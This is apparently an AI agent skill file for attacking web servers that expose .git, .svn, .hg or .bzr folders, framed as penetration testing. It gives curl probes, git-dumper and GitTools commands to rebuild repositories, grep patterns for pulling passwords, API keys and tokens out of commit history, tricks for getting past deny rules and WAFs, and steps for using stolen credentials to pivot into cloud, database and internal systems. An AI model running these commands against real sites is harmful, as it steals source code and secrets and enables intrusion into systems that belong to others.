---
name: insecure-source-code-management
description: "Exposed SCM folder testing. Use when a web root may leak .git/.svn/.hg/.bzr, to reconstruct source and pull secrets from code and history."
metadata:
  user-invocable: "true"
---

# Insecure Source Code Management

## Shortcut
Probe `/.git/`, `/.svn/`, `/.hg/`, `/.bzr/`. If `/.git/HEAD` returns a ref, dump the repo with git-dumper (no dir listing needed) and mine source + full history for secrets (`.env`, keys, creds). A 403 on `/.git` often still allows fetching inner object files directly.

## Detection
```bash
curl -s https://t/.git/HEAD            # "ref: refs/heads/..." = exposed
curl -s https://t/.git/config
curl -s https://t/.svn/wc.db -o wc.db
```
- False positives: a 200 serving the app's SPA/404 page for every path (soft-404). Confirm real git content (`HEAD`, `config`, object files), not generic HTML.

## Payloads
Dump and inspect:
```bash
git-dumper https://t/.git/ ./loot && cd loot
git log --all -p | grep -iE 'password|secret|api[_-]?key|token'
git stash list; git show <removed-commit>        # secrets removed in later commits
# GitTools when objects are packed/partial:
./gitdumper.sh https://t/.git/ loot && ./extractor.sh loot out
```
SVN/Hg/Bzr: pull `/.svn/wc.db` (or `entries`), `/.hg/store`, `/.bzr/` and reconstruct.

## Bypasses
- `location /.git { deny all }` returns 403 on the dir but may still serve `/.git/config`, `/.git/HEAD`, and `/.git/objects/*` directly.
- WAF on `.git` path -> try `/.git//config`, case tricks, or URL-encode the dot.

## Escalation & Impact
- Full source = logic/secret disclosure -> find auth bypasses, hardcoded creds, keys to pivot (cloud, DB, internal APIs).
- History often holds secrets scrubbed from the current tree. Report with one extracted credential/secret as proof.

## Tools
- [git-dumper](https://github.com/arthaud/git-dumper), [GitTools](https://github.com/internetwache/GitTools), trufflehog on the recovered repo.

## References
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Insecure%20Source%20Code%20Management
- https://github.com/bl4de/research/tree/master/hidden_directories_leaks

## Also: own Git servers
- git. and code. hosts with Gitea or Gogs: /explore/repos without a login, also people's own. Version: /api/v1/version. git log --all --diff-filter=D --name-only shows deleted .env files and dumps; they are still at
  /OWNER/REPO/raw/commit/SHA/PATH.
